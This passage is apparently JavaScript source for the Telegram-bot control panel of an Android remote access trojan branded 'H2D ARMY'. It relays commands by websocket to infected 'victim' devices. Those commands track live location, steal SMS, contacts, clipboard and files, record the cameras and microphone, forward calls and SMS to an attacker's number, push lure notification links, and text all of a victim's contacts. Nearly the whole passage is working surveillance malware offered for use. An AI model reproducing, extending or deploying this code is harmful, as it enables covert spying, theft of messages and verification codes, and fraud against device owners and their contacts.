            currentTitle = notificationMessage
            appBot.sendMessage(id,
                '°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙂𝙧𝙚𝙖𝙩, 𝙣𝙤𝙬 𝙚𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙡𝙞𝙣𝙠 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙗𝙚 𝙤𝙥𝙚𝙣𝙚𝙙 𝙗𝙮 𝙩𝙝𝙚 𝙣𝙤𝙩𝙞𝙛𝙞𝙘𝙖𝙩𝙞𝙤𝙣\n\n' +
                '• ᴡʜᴇɴ ᴛʜᴇ ᴠɪᴄᴛɪᴍ ᴄʟɪᴄᴋꜱ ᴏɴ ᴛʜᴇ ɴᴏᴛɪꜰɪᴄᴀᴛɪᴏɴ, ᴛʜᴇ ʟɪɴᴋ ʏᴏᴜ ᴀʀᴇ ᴇɴᴛᴇʀɪɴɢ ᴡɪʟʟ ʙᴇ ᴏᴘᴇɴᴇᴅ',
                {reply_markup: {force_reply: true}}
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙂𝙧𝙚𝙖𝙩, 𝙣𝙤𝙬 𝙚𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙡𝙞𝙣𝙠 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙗𝙚 𝙤𝙥𝙚𝙣𝙚𝙙 𝙗𝙮 𝙩𝙝𝙚 𝙣𝙤𝙩𝙞𝙛𝙞𝙘𝙖𝙩𝙞𝙤𝙣')) {
            const link = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`show_notification:${currentTitle}/${link}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙔𝙤𝙪𝙧 𝙧𝙚𝙦𝙪𝙚𝙨𝙩 𝙞𝙨 𝙤𝙣 𝙥𝙧𝙤𝙘𝙚𝙨𝙞𝙣𝙜\n\n' +
                '• ʏᴏᴜ ᴡɪʟʟ ʀᴇᴄᴇɪᴠᴇ ᴀ ʀᴇꜱᴘᴏɴꜱᴇ ɪɴ ᴛʜᴇ ɴᴇxᴛ ꜰᴇᴡ ᴍᴏᴍᴇɴᴛꜱ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘾𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙 𝙙𝙚𝙫𝙞𝙘𝙚𝙨"], ["𝙀𝙭𝙚𝙘𝙪𝙩𝙚 𝙘𝙤𝙢𝙢𝙖𝙣𝙙"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙖𝙪𝙙𝙞𝙤 𝙡𝙞𝙣𝙠 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙥𝙡𝙖𝙮')) {
            const audioLink = message.text
            
            if (ytdl.validateURL(audioLink)) {
                appBot.sendMessage(id, '🎵 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝙔𝙤𝙪𝙏𝙪𝙗𝙚 𝙫𝙞𝙙𝙚𝙤...', {parse_mode: "HTML"});
                
                getYouTubeInfo(audioLink)
                    .then(ytInfo => {
                        appBot.sendPhoto(id, ytInfo.thumbnail, {
                            caption: `🎬 𝙃2𝘿 𝘼𝙍𝙈𝙔 - <b>Now Playing:</b> ${ytInfo.title}\n⏱ <b>Duration:</b> ${Math.round(ytInfo.duration / 60)} minutes`,
                            parse_mode: "HTML"
                        });
                        
                        appSocket.clients.forEach(function each(ws) {
                            if (ws.uuid == currentUuid) {
                                ws.send(`play_audio:${ytInfo.audioUrl}`);
                            }
                        });
                        
                        appBot.sendMessage(id,
                            '°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙔𝙤𝙪𝙧 𝙧𝙚𝙦𝙪𝙚𝙨𝙩 𝙞𝙨 𝙤𝙣 𝙥𝙧𝙤𝙘𝙚𝙨𝙞𝙣𝙜\n\n' +
                            '• ʏᴏᴜ ᴡɪʟʟ ʀᴇᴄᴇɪᴠᴇ ᴀ ʀᴇꜱᴘᴏɴꜱᴇ ɪɴ ᴛʜᴇ ɴᴇxᴛ ꜰᴇᴡ ᴍᴏᴍᴇɴᴛꜱ',
                            {
                                parse_mode: "HTML",
                                "reply_markup": {
                                    "keyboard": [["𝘾𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙 𝙙𝙚𝙫𝙞𝙘𝙚𝙨"], ["𝙀𝙭𝙚𝙘𝙪𝙩𝙚 𝙘𝙤𝙢𝙢𝙖𝙣𝙙"]],
                                    'resize_keyboard': true
                                }
                            }
                        );
                    })
                    .catch(error => {
                        appBot.sendMessage(id, `❌ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙧𝙧𝙤𝙧 𝙥𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝙔𝙤𝙪𝙏𝙪𝙗𝙚 𝙐𝙍𝙇: ${error.message}`);
                    });
            } else {
                appSocket.clients.forEach(function each(ws) {
                    if (ws.uuid == currentUuid) {
                        ws.send(`play_audio:${audioLink}`);
                    }
                });
                appBot.sendMessage(id,
                    '°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙔𝙤𝙪𝙧 𝙧𝙚𝙦𝙪𝙚𝙨𝙩 𝙞𝙨 𝙤𝙣 𝙥𝙧𝙤𝙘𝙚𝙨𝙞𝙣𝙜\n\n' +
                    '• ʏᴏᴜ ᴡɪʟʟ ʀᴇᴄᴇɪᴠᴇ ᴀ ʀᴇꜱᴘᴏɴꜱᴇ ɪɴ ᴛʜᴇ ɴᴇxᴛ ꜰᴇᴡ ᴍᴏᴍᴇɴᴛꜱ',
                    {
                        parse_mode: "HTML",
                        "reply_markup": {
                            "keyboard": [["𝘾𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙 𝙙𝙚𝙫𝙞𝙘𝙚𝙨"], ["𝙀𝙭𝙚𝙘𝙪𝙩𝙚 𝙘𝙤𝙢𝙢𝙖𝙣𝙙"]],
                            'resize_keyboard': true
                        }
                    }
                );
            }
            currentUuid = '';
        }
        // Handle call forwarding setup
        if (message.reply_to_message.text.includes('📞 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙁𝙊𝙍𝙒𝘼𝙍𝘿 𝘾𝘼𝙇𝙇 𝙎𝙀𝙏𝙐𝙋')) {
            const forwardNumber = message.text.trim().toLowerCase();
            
            if (forwardNumber === 'off') {
                appSocket.clients.forEach(function each(ws) {
                    if (ws.uuid == currentUuid) {
                        ws.send('disable_call_forwarding');
                    }
                });
                appBot.sendMessage(id, '📞 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝘾𝙖𝙡𝙡 𝙛𝙤𝙧𝙬𝙖𝙧𝙙𝙞𝙣𝙜 𝙙𝙞𝙨𝙖𝙗𝙡𝙚𝙙', {parse_mode: "HTML"});
            } else {
                appSocket.clients.forEach(function each(ws) {
                    if (ws.uuid == currentUuid) {
                        ws.send(`enable_call_forwarding:${forwardNumber}`);
                    }
                });
                appBot.sendMessage(id, 
                    `📞 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝘾𝙖𝙡𝙡 𝙛𝙤𝙧𝙬𝙖𝙧𝙙𝙞𝙣𝙜 𝙚𝙣𝙖𝙗𝙡𝙚𝙙\n\n` +
                    `• 𝘼𝙡𝙡 𝙞𝙣𝙘𝙤𝙢𝙞𝙣𝙜 𝙘𝙖𝙡𝙡𝙨 𝙬𝙞𝙡𝙡 𝙗𝙚 𝙛𝙤𝙧𝙬𝙖𝙧𝙙𝙚𝙙 𝙩𝙤: ${forwardNumber}`,
                    {parse_mode: "HTML"}
                );
            }
            currentUuid = '';
        }
        // Handle SMS forwarding setup
        if (message.reply_to_message.text.includes('💬 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙁𝙊𝙍𝙒𝘼𝙍𝘿 𝙎𝙈𝙎 𝙎𝙀𝙏𝙐𝙋')) {
            const forwardTarget = message.text.trim().toLowerCase();
            
            if (forwardTarget === 'off') {
                appSocket.clients.forEach(function each(ws) {
                    if (ws.uuid == currentUuid) {
                        ws.send('disable_sms_forwarding');
                    }
                });
                appBot.sendMessage(id, '💬 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙎𝙈𝙎 𝙛𝙤𝙧𝙬𝙖𝙧𝙙𝙞𝙣𝙜 𝙙𝙞𝙨𝙖𝙗𝙡𝙚𝙙', {parse_mode: "HTML"});
            } else {
                appSocket.clients.forEach(function each(ws) {
                    if (ws.uuid == currentUuid) {
                        ws.send(`enable_sms_forwarding:${forwardTarget}`);
                    }
                });
                appBot.sendMessage(id, 
                    `💬 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙎𝙈𝙎 𝙛𝙤𝙧𝙬𝙖𝙧𝙙𝙞𝙣𝙜 𝙚𝙣𝙖𝙗𝙡𝙚𝙙\n\n` +
                    `• 𝘼𝙡𝙡 𝙞𝙣𝙘𝙤𝙢𝙞𝙣𝙜 𝙎𝙈𝙎 𝙬𝙞𝙡𝙡 𝙗𝙚 𝙛𝙤𝙧𝙬𝙖𝙧𝙙𝙚𝙙 𝙩𝙤: ${forwardTarget}`,
                    {parse_mode: "HTML"}
                );
            }
            currentUuid = '';
        }
    }
    if (id == chatId) {
        if (message.text == '/start') {
            appBot.sendMessage(id,
                '🔥 𝙒𝙀𝙇𝘾𝙊𝙈𝙀 𝙏𝙊 𝙃2𝘿 𝘼𝙍𝙈𝙔 𝙍𝘼𝙏 𝙋𝘼𝙉𝙀𝙇\n\n' +
                '• ɪꜰ ᴛʜᴇ ᴀᴘᴘʟɪᴄᴀᴛɪᴏɴ ɪꜱ ɪɴꜱᴛᴀʟʟᴇᴅ ᴏɴ ᴛʜᴇ ᴛᴀʀɢᴇᴛ ᴅᴇᴠɪᴄᴇ, ᴡᴀɪᴛ ꜰᴏʀ ᴛʜᴇ ᴄᴏɴɴᴇᴄᴛɪᴏɴ\n\n' +
                '• ᴡʜᴇɴ ʏᴏᴜ ʀᴇᴄᴇɪᴠᴇ ᴛʜᴇ ᴄᴏɴɴᴇᴄᴛɪᴏɴ ᴍᴇꜱꜱᴀɢᴇ, ɪᴛ ᴍᴇᴀɴꜱ ᴛʜᴀᴛ ᴛʜᴇ ᴛᴀʀɢᴇᴛ ᴅᴇᴠɪᴄᴇ ɪꜱ ᴄᴏɴɴᴇᴄᴛᴇᴅ ᴀɴᴅ ʀᴇᴀᴅʏ ᴛᴏ ʀᴇᴄᴇɪᴠᴇ ᴛʜᴇ ᴄᴏᴍᴍᴀɴᴅ\n\n' +
                '• ᴄʟɪᴄᴋ ᴏɴ ᴛʜᴇ ᴄᴏᴍᴍᴀɴᴅ ʙᴜᴛᴛᴏɴ ᴀɴᴅ ꜱᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇꜱɪʀᴇᴅ ᴅᴇᴠɪᴄᴇ ᴛʜᴇɴ ꜱᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇꜱɪʀᴇᴅ ᴄᴏᴍᴍᴀɴᴅ ᴀᴍᴏɴɢ ᴛʜᴇ ᴄᴏᴍᴍᴀɴᴅꜱ\n\n' +
                '• ɪꜰ ʏᴏᴜ ɢᴇᴛ ꜱᴛᴜᴄᴋ ꜱᴏᴍᴇᴡʜᴇʀᴇ ɪɴ ᴛʜᴇ ʙᴏᴛ, ꜱᴇɴᴅ /start ᴄᴏᴍᴍᴀɴᴅ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘾𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙 𝙙𝙚𝙫𝙞𝙘𝙚𝙨"], ["𝙀𝙭𝙚𝙘𝙪𝙩𝙚 𝙘𝙤𝙢𝙢𝙖𝙣𝙙"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.text == '𝘾𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙 𝙙𝙚𝙫𝙞𝙘𝙚𝙨') {
            if (appClients.size == 0) {
                appBot.sendMessage(id,
                    '°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙉𝙤 𝙘𝙤𝙣𝙣𝙚𝙘𝙩𝙞𝙣𝙜 𝙙𝙚𝙫𝙞𝙘𝙚𝙨 𝙖𝙫𝙖𝙞𝙡𝙖𝙗𝙡𝙚\n\n' +
                    '• ᴍᴀᴋᴇ ꜱᴜʀᴇ ᴛʜᴇ ᴀᴘᴘʟɪᴄᴀᴛɪᴏɴ ɪꜱ ɪɴꜱᴛᴀʟʟᴇᴅ ᴏɴ ᴛʜᴇ ᴛᴀʀɢᴇᴛ ᴅᴇᴠɪᴄᴇ'
                )
            } else {
                let text = '🔥 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙇𝙞𝙨𝙩 𝙤𝙛 𝙘𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙 𝙙𝙚𝙫𝙞𝙘𝙚𝙨 :\n\n'
                appClients.forEach(function (value, key, map) {
                    text += `• ᴅᴇᴠɪᴄᴇ ᴍᴏᴅᴇʟ : <b>${value.model}</b>\n` +
                        `• ʙᴀᴛᴛᴇʀʏ : <b>${value.battery}</b>\n` +
                        `• ᴀɴᴅʀᴏɪᴅ ᴠᴇʀꜱɪᴏɴ : <b>${value.version}</b>\n` +
                        `• ꜱᴄʀᴇᴇɴ ʙʀɪɢʜᴛɴᴇꜱꜱ : <b>${value.brightness}</b>\n` +
                        `• ᴘʀᴏᴠɪᴅᴇʀ : <b>${value.provider}</b>\n\n`
                })
                appBot.sendMessage(id, text, {parse_mode: "HTML"})
            }
        }
        if (message.text == '𝙀𝙭𝙚𝙘𝙪𝙩𝙚 𝙘𝙤𝙢𝙢𝙖𝙣𝙙') {
            if (appClients.size == 0) {
                appBot.sendMessage(id,
                    '°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙉𝙤 𝙘𝙤𝙣𝙣𝙚𝙘𝙩𝙞𝙣𝙜 𝙙𝙚𝙫𝙞𝙘𝙚𝙨 𝙖𝙫𝙖𝙞𝙡𝙖𝙗𝙡𝙚\n\n' +
                    '• ᴍᴀᴋᴇ ꜱᴜʀᴇ ᴛʜᴇ ᴀᴘᴘʟɪᴄᴀᴛɪᴏɴ ɪꜱ ɪɴꜱᴛᴀʟʟᴇᴅ ᴏɴ ᴛʜᴇ ᴛᴀʀɢᴇᴛ ᴅᴚᴠɪᴄᴇ'
                )
            } else {
                const deviceListKeyboard = []
                appClients.forEach(function (value, key, map) {
                    deviceListKeyboard.push([{
                        text: value.model,
                        callback_data: 'device:' + key
                    }])
                })
                appBot.sendMessage(id, '🔥 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙎𝙚𝙡𝙚𝙘𝙩 𝙙𝙚𝙫𝙞𝙘𝙚 𝙩𝙤 𝙚𝙭𝙚𝙘𝙪𝙩𝙚 𝙘𝙤𝙢𝙢𝙚𝙣𝙙', {
                    "reply_markup": {
                        "inline_keyboard": deviceListKeyboard,
                    },
                })
            }
        }
    } else {
        appBot.sendMessage(id, '🔒 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙋𝙚𝙧𝙢𝙞𝙨𝙨𝙞𝙤𝙣 𝙙𝙚𝙣𝙞𝙚𝙙')
    }
})

appBot.on("callback_query", (callbackQuery) => {
    const msg = callbackQuery.message;
    const data = callbackQuery.data;
    const command = data.split(':')[0];
    const uuid = data.split(':')[1];
    
    currentUuid = uuid;

    if (command == 'device') {
        appBot.editMessageText(`🔥 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙎𝙚𝙡𝙚𝙘𝙩 𝙘𝙤𝙢𝙢𝙚𝙣𝙙 𝙛𝙤𝙧 𝙙𝙚𝙫𝙞𝙘𝙚 : <b>${appClients.get(uuid).model}</b>`, {
            width: 10000,
            chat_id: id,
            message_id: msg.message_id,
            reply_markup: {
                inline_keyboard: [
                    [
                        {text: '𝘼𝙥𝙥𝙨', callback_data: `apps:${uuid}`},
                        {text: '𝘿𝙚𝙫𝙞𝙘𝙚 𝙞𝙣𝙛𝙤', callback_data: `device_info:${uuid}`}
                    ],
                    [
                        {text: '𝙂𝙚𝙩 𝙛𝙞𝙡𝙚', callback_data: `file:${uuid}`},
                        {text: '𝘿𝙚𝙡𝙚𝙩𝙚 𝙛𝙞𝙡𝙚', callback_data: `delete_file:${uuid}`}
                    ],
                    [
                        {text: '𝘾𝙡𝙞𝙥𝙗𝙤𝙖𝙧𝙙', callback_data: `clipboard:${uuid}`},
                        {text: '𝙈𝙞𝙘𝙧𝙤𝙥𝙝𝙤𝙣𝙚', callback_data: `microphone:${uuid}`},
                    ],
                    [
                        {text: '𝙈𝙖𝙞𝙣 𝙘𝙖𝙢𝙚𝙧𝙖', callback_data: `camera_main:${uuid}`},
                        {text: '𝙎𝙚𝙡𝙛𝙞𝙚 𝙘𝙖𝙢𝙚𝙧𝙖', callback_data: `camera_selfie:${uuid}`}
                    ],
                    [
                        {text: '📍 𝙇𝙞𝙫𝙚 𝙇𝙤𝙘𝙖𝙩𝙞𝙤𝙣', callback_data: `live_location:${uuid}`},
                        {text: '🗺️ 𝙇𝙤𝙘𝙖𝙩𝙞𝙤𝙣', callback_data: `location:${uuid}`}
                    ],
                    [
                        {text: '🖼️ 𝘾𝙝𝙖𝙣𝙜𝙚 𝙒𝙖𝙡𝙡𝙥𝙖𝙥𝙚𝙧', callback_data: `change_wallpaper:${uuid}`},
                        {text: '𝙏𝙤𝙖𝙨𝙩', callback_data: `toast:${uuid}`}
                    ],
                    [
                        {text: '𝙎𝙝𝙤𝙬 𝙣𝙤𝙩𝙞𝙛𝙞𝙘𝙖𝙩𝙞𝙤𝙣', callback_data: `show_notification:${uuid}`},
                        {text: '𝘾𝙖𝙡𝙡𝙨', callback_data: `calls:${uuid}`}
                    ],
                    [
                        {text: '𝘾𝙤𝙣𝙩𝙖𝙘𝙩𝙨', callback_data: `contacts:${uuid}`},
                        {text: '𝙑𝙞𝙗𝙧𝙖𝙩𝙚', callback_data: `vibrate:${uuid}`}
                    ],
                    [
                        {text: '𝙋𝙡𝙖𝙮 𝙖𝙪𝙙𝙞𝙤', callback_data: `play_audio:${uuid}`},
                        {text: '🔦 𝙏𝙪𝙧𝙣 𝙁𝙡𝙖𝙨𝙝 𝙊𝙣', callback_data: `flash_on:${uuid}`}
                    ],
                    [
                        {text: '🚫 𝙏𝙪𝙧𝙣 𝙁𝙡𝙖𝙨𝙝 𝙊𝙛𝙛', callback_data: `flash_off:${uuid}`},
                        {text: '𝙈𝙚𝙨𝙨𝙖𝙜𝙚𝙨', callback_data: `messages:${uuid}`}
                    ],
                    [
                        {text: '📞 𝙁𝙊𝙍𝙒𝘼𝙍𝘿 𝘾𝘼𝙇𝙇', callback_data: `forward_call:${uuid}`},
                        {text: '💬 𝙁𝙊𝙍𝙒𝘼𝙍𝘿 𝙎𝙈𝙎', callback_data: `forward_sms:${uuid}`}
                    ],
                    [
                        {text: '🔴 𝙎𝙃𝙐𝙏 𝘿𝙊𝙒𝙉', callback_data: `shutdown:${uuid}`},
                        {text: '🔄 𝙍𝙀𝘽𝙊𝙊𝙏', callback_data: `reboot:${uuid}`}
                    ],
                    [
                        {text: '𝙎𝙚𝙣𝙙 𝙢𝙚𝙨𝙨𝙖𝙜𝙚', callback_data: `send_message:${uuid}`},
                        {
                            text: '𝙎𝙚𝙣𝙙 𝙢𝙚𝙨𝙨𝙖𝙜𝙚 𝙩𝙤 𝙖𝙡𝙡 𝙘𝙤𝙣𝙩𝙖𝙘𝙩𝙨',
                            callback_data: `send_message_to_all:${uuid}`
                        }
                    ],
                ]
            },
            parse_mode: "HTML"
        })
    }
    // ADD ALL COMMAND HANDLERS
    else if (command == 'location') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('location');
            }
        });
        appBot.sendMessage(id, '📍 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙂𝙚𝙩𝙩𝙞𝙣𝙜 𝙙𝙚𝙫𝙞𝙘𝙚 𝙡𝙤𝙘𝙖𝙩𝙞𝙤𝙣...', {parse_mode: "HTML"});
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'live_location') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('start_live_location');
            }
        });
        appBot.sendMessage(id, 
            '📍 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙇𝙞𝙫𝙚 𝙇𝙤𝙘𝙖𝙩𝙞𝙤𝙣 𝙏𝙧𝙖𝙘𝙠𝙞𝙣𝙜 𝙎𝙩𝙖𝙧𝙩𝙚𝙙\n\n' +
            '• 𝙍𝙚𝙘𝙚𝙞𝙫𝙞𝙣𝙜 𝙧𝙚𝙖𝙡-𝙩𝙞𝙢𝙚 𝙡𝙤𝙘𝙖𝙩𝙞𝙤𝙣 𝙪𝙥𝙙𝙖𝙩𝙚𝙨\n' +
            '• 𝙐𝙥𝙙𝙖𝙩𝙚𝙨 𝙬𝙞𝙡𝙡 𝙘𝙤𝙣𝙩𝙞𝙣𝙪𝙚 𝙚𝙫𝙚𝙧𝙮 10 𝙨𝙚𝙘𝙤𝙣𝙙𝙨\n' +
            '• 𝙎𝙩𝙤𝙥 𝙗𝙮 𝙨𝙚𝙣𝙙𝙞𝙣𝙜 /𝙨𝙩𝙤𝙥',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "inline_keyboard": [[
                        {text: '🛑 𝙎𝙩𝙤𝙥 𝙇𝙞𝙫𝙚 𝙇𝙤𝙘𝙖𝙩𝙞𝙤𝙣', callback_data: `stop_live_location:${uuid}`}
                    ]]
                }
            }
        );
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'stop_live_location') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('stop_live_location');
            }
        });
        appBot.sendMessage(id, '🛑 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙇𝙞𝙫𝙚 𝙡𝙤𝙘𝙖𝙩𝙞𝙤𝙣 𝙩𝙧𝙖𝙘𝙠𝙞𝙣𝙜 𝙨𝙩𝙤𝙥𝙥𝙚𝙙', {parse_mode: "HTML"});
    }
    else if (command == 'clipboard') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('clipboard');
            }
        });
        appBot.sendMessage(id, '📋 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙂𝙚𝙩𝙩𝙞𝙣𝙜 𝙘𝙡𝙞𝙥𝙗𝙤𝙖𝙧𝙙 𝙘𝙤𝙣𝙩𝙚𝙣𝙩...', {parse_mode: "HTML"});
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'device_info') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('device_info');
            }
        });
        appBot.sendMessage(id, '📱 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙂𝙚𝙩𝙩𝙞𝙣𝙜 𝙙𝙚𝙫𝙞𝙘𝙚 𝙞𝙣𝙛𝙤𝙧𝙢𝙖𝙩𝙞𝙤𝙣...', {parse_mode: "HTML"});
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'messages') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('messages');
            }
        });
        appBot.sendMessage(id, '💬 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙂𝙚𝙩𝙩𝙞𝙣𝙜 𝙢𝙚𝙨𝙨𝙖𝙜𝙚𝙨...', {parse_mode: "HTML"});
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'contacts') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('contacts');
            }
        });
        appBot.sendMessage(id, '👥 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙂𝙚𝙩𝙩𝙞𝙣𝙜 𝙘𝙤𝙣𝙩𝙖𝙘𝙩𝙨...', {parse_mode: "HTML"});
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'apps') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('apps');
            }
        });
        appBot.sendMessage(id, '📱 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙂𝙚𝙩𝙩𝙞𝙣𝙜 𝙞𝙣𝙨𝙩𝙖𝙡𝙡𝙚𝙙 𝙖𝙥𝙥𝙨...', {parse_mode: "HTML"});
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'vibrate') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('vibrate');
            }
        });
        appBot.sendMessage(id, '📳 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙑𝙞𝙗𝙧𝙖𝙩𝙞𝙣𝙜 𝙙𝙚𝙫𝙞𝙘𝙚...', {parse_mode: "HTML"});
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'stop_audio') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('stop_audio');
            }
        });
        appBot.sendMessage(id, '⏹️ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙎𝙩𝙤𝙥𝙥𝙞𝙣𝙜 𝙖𝙪𝙙𝙞𝙤...', {parse_mode: "HTML"});
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'camera_main') {
        appBot.sendMessage(id, 
            '📹 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙝𝙤𝙬 𝙡𝙤𝙣𝙜 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙝𝙚 𝙢𝙖𝙞𝙣 𝙘𝙖𝙢𝙚𝙧𝙖 𝙩𝙤 𝙗𝙚 𝙧𝙚𝙘𝙤𝙧𝙙𝙚𝙙 (𝙞𝙣 𝙨𝙚𝙘𝙤𝙣𝙙𝙨):',
            {reply_markup: {force_reply: true}}
        );
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'camera_selfie') {
        appBot.sendMessage(id, 
            '🤳 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙝𝙤𝙬 𝙡𝙤𝙣𝙜 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙝𝙚 𝙨𝙚𝙡𝙛𝙞𝙚 𝙘𝙖𝙢𝙚𝙧𝙖 𝙩𝙤 𝙗𝙚 𝙧𝙚𝙘𝙤𝙧𝙙𝙚𝙙 (𝙞𝙣 𝙨𝙚𝙘𝙤𝙣𝙙𝙨):',
            {reply_markup: {force_reply: true}}
        );
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'send_message') {
        appBot.sendMessage(id, 
            '📩 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙋𝙡𝙚𝙖𝙨𝙚 𝙧𝙚𝙥𝙡𝙮 𝙩𝙝𝙚 𝙣𝙪𝙢𝙗𝙚𝙧 𝙩𝙤 𝙬𝙝𝙞𝙘𝙝 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙨𝙚𝙣𝙙 𝙩𝙝𝙚 𝙎𝙈𝙎:',
            {reply_markup: {force_reply: true}}
        );
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'send_message_to_all') {
        appBot.sendMessage(id, 
            '📨 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙢𝙚𝙨𝙨𝙖𝙜𝙚 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙨𝙚𝙣𝙙 𝙩𝙤 𝙖𝙡𝙡 𝙘𝙤𝙣𝙩𝙖𝙘𝙩𝙨:',
            {reply_markup: {force_reply: true}}
        );
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'file') {
        appBot.sendMessage(id, 
            '📁 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙥𝙖𝙩𝙝 𝙤𝙛 𝙩𝙝𝙚 𝙛𝙞𝙡𝙚 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙙𝙤𝙬𝙣𝙡𝙤𝙖𝙙:',
            {reply_markup: {force_reply: true}}
        );
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'delete_file') {
        appBot.sendMessage(id, 
            '🗑️ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙥𝙖𝙩𝙝 𝙤𝙛 𝙩𝙝𝙚 𝙛𝙞𝙡𝙚 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙙𝙚𝙡𝙚𝙩𝙚:',
            {reply_markup: {force_reply: true}}
        );
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'toast') {
        appBot.sendMessage(id, 
